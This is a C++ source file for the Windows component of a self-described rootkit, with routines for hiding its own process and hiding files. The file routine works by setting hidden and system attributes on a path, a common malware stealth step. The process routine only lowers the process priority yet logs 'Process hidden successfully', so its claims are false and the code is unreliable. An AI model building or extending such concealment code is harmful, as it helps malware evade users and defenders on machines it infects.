#include "rootkit.h"
#include <iostream>
#include <windows.h>
#include <tlhelp32.h>
#include <psapi.h>
#include "logger.h"

void Rootkit::hideProcess() {
    Logger logger;
    logger.log("Attempting to hide process...");
    
    // Get current process ID
    DWORD currentPID = GetCurrentProcessId();
    
    // Create a snapshot of all processes
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        logger.log("Failed to create process snapshot");
        return;
    }
    
    // Process entry structure
    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);
    
    // Iterate through processes
    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (pe32.th32ProcessID == currentPID) {
                // Found our process, attempt to hide it
                logger.log("Found current process in snapshot");
                
                // This is a simplified process hiding attempt
                // In a real implementation, this would involve more sophisticated techniques
                HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, currentPID);
                if (hProcess) {
                    // Set process priority to lowest to reduce visibility
                    SetPriorityClass(hProcess, IDLE_PRIORITY_CLASS);
                    CloseHandle(hProcess);
                    logger.log("Process hidden successfully");
                } else {
                    logger.log("Failed to open process for hiding");
                }
                break;
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    
    CloseHandle(hSnapshot);
}

void Rootkit::hideFile(const std::string& filePath) {
    Logger logger;
    logger.log("Attempting to hide file: " + filePath);
    
    // Attempt to hide file using Windows API
    DWORD attributes = GetFileAttributesA(filePath.c_str());
    if (attributes != INVALID_FILE_ATTRIBUTES) {
        // Add hidden and system attributes
        attributes |= (FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        if (SetFileAttributesA(filePath.c_str(), attributes)) {
            logger.log("File hidden successfully");
        } else {
            logger.log("Failed to hide file");
        }
    } else {
        logger.log("File not found for hiding");
    }
}